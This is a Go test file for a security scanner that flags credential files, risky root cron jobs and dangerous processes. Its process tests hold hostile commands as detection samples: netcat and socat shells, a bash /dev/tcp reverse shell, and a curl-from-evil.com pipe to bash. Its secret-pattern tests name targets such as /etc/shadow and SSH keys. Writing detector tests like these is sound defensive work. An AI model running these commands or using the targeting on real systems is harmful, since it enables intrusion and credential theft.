package scanners

import (
	"os"
	"path/filepath"
	"testing"
)

func TestSecretsExactAndSuffixMatching(t *testing.T) {
	// False positives that must NOT match
	fps := []struct {
		name string
		path string
	}{
		{"box-shadow.css", "/var/www/html/css/box-shadow.css"},
		{"shadow.png", "/var/www/html/img/shadow.png"},
		{"libshadow.so", "/usr/lib/libshadow.so"},
		{"shadowsocks.json", "/etc/shadowsocks.json"},
		{"commit_history.txt", "/home/user/commit_history.txt"},
		{".bash_history", "/home/user/.bash_history"},
		{"id_rsa.txt", "/home/user/docs/id_rsa.txt"},
	}

	for _, tc := range fps {
		isCrit, pat := matchCriticalPattern(tc.name, tc.path)
		if isCrit {
			t.Errorf("False positive detected: %s (path: %s) matched pattern '%s'", tc.name, tc.path, pat)
		}
	}

	// True positives that MUST match
	tps := []struct {
		name string
		path string
	}{
		{"shadow", "/etc/shadow"},
		{"gshadow", "/etc/gshadow"},
		{"sudoers", "/etc/sudoers"},
		{"credentials", "/home/user/.aws/credentials"},
		{"config", "/home/user/.kube/config"},
		{"id_rsa", "/home/user/.ssh/id_rsa"},
		{"id_ed25519", "/home/user/.ssh/id_ed25519"},
		{"id_rsa.backup", "/tmp/id_rsa.backup"},
		{"key.kdbx", "/home/user/keepass/key.kdbx"},
	}

	for _, tc := range tps {
		isCrit, _ := matchCriticalPattern(tc.name, tc.path)
		if !isCrit {
			t.Errorf("Expected true positive to match: %s (path: %s)", tc.name, tc.path)
		}
	}
}

func TestSecretsMediumMatching(t *testing.T) {
	if isMed, _ := matchMediumPattern("box-shadow.css"); isMed {
		t.Error("box-shadow.css should not match medium pattern")
	}

	validMedium := []string{".env", ".env.local", "config.php", "client.ovpn", "database.yml"}
	for _, f := range validMedium {
		if isMed, _ := matchMediumPattern(f); !isMed {
			t.Errorf("Expected %s to match medium pattern", f)
		}
	}
}

func TestCronjobInterpretedScriptAnalysis(t *testing.T) {
	// Initialize user context
	InitUserContext()
	userCtx := GetUserContext()
	if userCtx == nil {
		t.Skip("User context unavailable")
	}

	// Create a temporary script writable by current user
	tmpDir := t.TempDir()
	scriptPath := filepath.Join(tmpDir, "backup.py")
	if err := os.WriteFile(scriptPath, []byte("#!/usr/bin/env python3\nprint('hello')\n"), 0755); err != nil {
		t.Fatalf("Failed to create test script: %v", err)
	}

	// Analyze a root cron line running python3 with the writable script
	line := "* * * * * root /usr/bin/python3 " + scriptPath
	res := analyzeCronLine(line, "/etc/cron.d/test_backup")
	if res == nil {
		t.Fatal("Expected non-nil result from analyzeCronLine")
	}

	if !res.IsDangerous {
		t.Errorf("Expected interpreted script %s to be flagged as dangerous/writable", scriptPath)
	}
}

func TestCronCompoundAnomalousJob(t *testing.T) {
	InitUserContext()
	userCtx := GetUserContext()
	if userCtx == nil {
		t.Skip("User context unavailable")
	}

	line := "* * * * * root cd /var/www/ && sudo bash .mysecretcronjob.sh"
	res := analyzeCronLine(line, "/etc/cron.d/secret_job")
	if res == nil {
		t.Fatal("Expected non-nil result from analyzeCronLine")
	}

	if !res.IsDangerous {
		t.Errorf("Expected anomalous root cron job '%s' to be flagged as dangerous", line)
	}
	if res.RiskLevel != "CRITICAL" {
		t.Errorf("Expected CRITICAL risk level for anomalous root cron job, got: %s", res.RiskLevel)
	}
	if res.Reason == "" {
		t.Error("Expected non-empty reason for flagged cron job")
	}
}

func TestCheckProcessDanger(t *testing.T) {
	userShells := map[int]string{
		33: "/usr/sbin/nologin", // www-data
	}

	// Benign processes must NOT be dangerous
	benign := []string{
		"/sbin/init splash",
		"/lib/systemd/systemd-journald",
		"/lib/systemd/systemd-udevd",
		"/usr/sbin/rsyslogd -n",
		"/usr/sbin/sshd -D",
		"/usr/sbin/apache2 -k start",
		"nginx: master process /usr/sbin/nginx",
	}
	for _, cmd := range benign {
		isDang, _ := checkProcessDanger(cmd, 0, userShells)
		if isDang {
			t.Errorf("False positive on benign system process: %s", cmd)
		}
	}

	// Malicious / dangerous processes MUST be flagged
	malicious := []struct {
		cmd string
		uid int
	}{
		{"gdb -p 1234", 0},
		{"nc -l -p 4444 -e /bin/sh", 0},
		{"socat TCP-LISTEN:1337,fork EXEC:/bin/bash", 0},
		{"bash -i >& /dev/tcp/10.10.10.10/4444 0>&1", 0},
		{"curl http://evil.com/sh | bash", 0},
		{"/bin/bash", 33}, // www-data running bash
	}
	for _, tc := range malicious {
		isDang, reason := checkProcessDanger(tc.cmd, tc.uid, userShells)
		if !isDang {
			t.Errorf("Expected dangerous process to be flagged: %s", tc.cmd)
		}
		if reason == "" {
			t.Errorf("Expected reason for dangerous process: %s", tc.cmd)
		}
	}
}

func TestScanRootSecrets_CustomRootAndUnreadable(t *testing.T) {
	tmpDir := t.TempDir()

	// Create a simulated root structure under tmpDir
	sshDir := filepath.Join(tmpDir, "root", ".ssh")
	if err := os.MkdirAll(sshDir, 0700); err != nil {
		t.Fatal(err)
	}

	// 1. Readable private key -> MUST be flagged as CRITICAL
	idRsa := filepath.Join(sshDir, "id_rsa")
	if err := os.WriteFile(idRsa, []byte("-----BEGIN OPENSSH PRIVATE KEY-----\ntest\n"), 0600); err != nil {
		t.Fatal(err)
	}

	files, contents := ScanRootSecrets(tmpDir)
	foundKey := false
	for _, f := range files {
		if f.Path == idRsa {
			foundKey = true
			if f.RiskLevel != "CRITICAL" {
				t.Errorf("Expected CRITICAL risk level for readable id_rsa, got: %s", f.RiskLevel)
			}
		}
	}
	if !foundKey {
		t.Errorf("Expected readable id_rsa in customRoot to be detected by ScanRootSecrets")
	}
	if len(contents) == 0 {
		t.Errorf("Expected preview content for readable id_rsa")
	}

	// 2. Unreadable private key (mode 0000) -> MUST NOT be flagged as CRITICAL false positive
	// Note: If running as root in container, chmod 0000 still allows read, so check if unreadable
	unreadableKey := filepath.Join(sshDir, "id_unreadable")
	if err := os.WriteFile(unreadableKey, []byte("-----BEGIN RSA PRIVATE KEY-----\nsecret\n"), 0000); err != nil {
		t.Fatal(err)
	}
	if previewFirstLine(unreadableKey) == "" {
		// Truly unreadable by test runner
		filesUnread, _ := ScanRootSecrets(tmpDir)
		for _, f := range filesUnread {
			if f.Path == unreadableKey {
				t.Errorf("Unreadable file %s should NOT be flagged as a critical secret finding", unreadableKey)
			}
		}
	}

	// 3. Negative boundary test: empty custom root yields zero findings and does not touch host /root
	emptyDir := t.TempDir()
	emptyFiles, _ := ScanRootSecrets(emptyDir)
	if len(emptyFiles) > 0 {
		t.Errorf("Expected 0 findings in empty custom root, got %d", len(emptyFiles))
	}
}

func TestScanMailSpools_CustomRoot(t *testing.T) {
	tmpDir := t.TempDir()
	mailDir := filepath.Join(tmpDir, "var", "mail")
	if err := os.MkdirAll(mailDir, 0755); err != nil {
		t.Fatal(err)
	}

	spoolFile := filepath.Join(mailDir, "testuser")
	spoolContent := "From: admin@local\nSubject: Password Reset\nYour temporary password is: Secret123!\n"
	if err := os.WriteFile(spoolFile, []byte(spoolContent), 0644); err != nil {
		t.Fatal(err)
	}

	files, contents := ScanMailSpools(tmpDir)
	foundSpool := false
	for _, f := range files {
		if f.Path == spoolFile {
			foundSpool = true
			if f.RiskLevel != "CRITICAL" {
				t.Errorf("Expected CRITICAL risk level for mailbox with password, got %s", f.RiskLevel)
			}
		}
	}
	if !foundSpool {
		t.Errorf("Expected mailbox spool under customRoot to be detected by ScanMailSpools")
	}
	if len(contents) == 0 {
		t.Errorf("Expected content snippet for mailbox spool with password")
	}

	// Negative boundary test: empty custom root yields 0 findings
	emptyDir := t.TempDir()
	emptyFiles, _ := ScanMailSpools(emptyDir)
	if len(emptyFiles) > 0 {
		t.Errorf("Expected 0 findings in empty custom root, got %d", len(emptyFiles))
	}
}
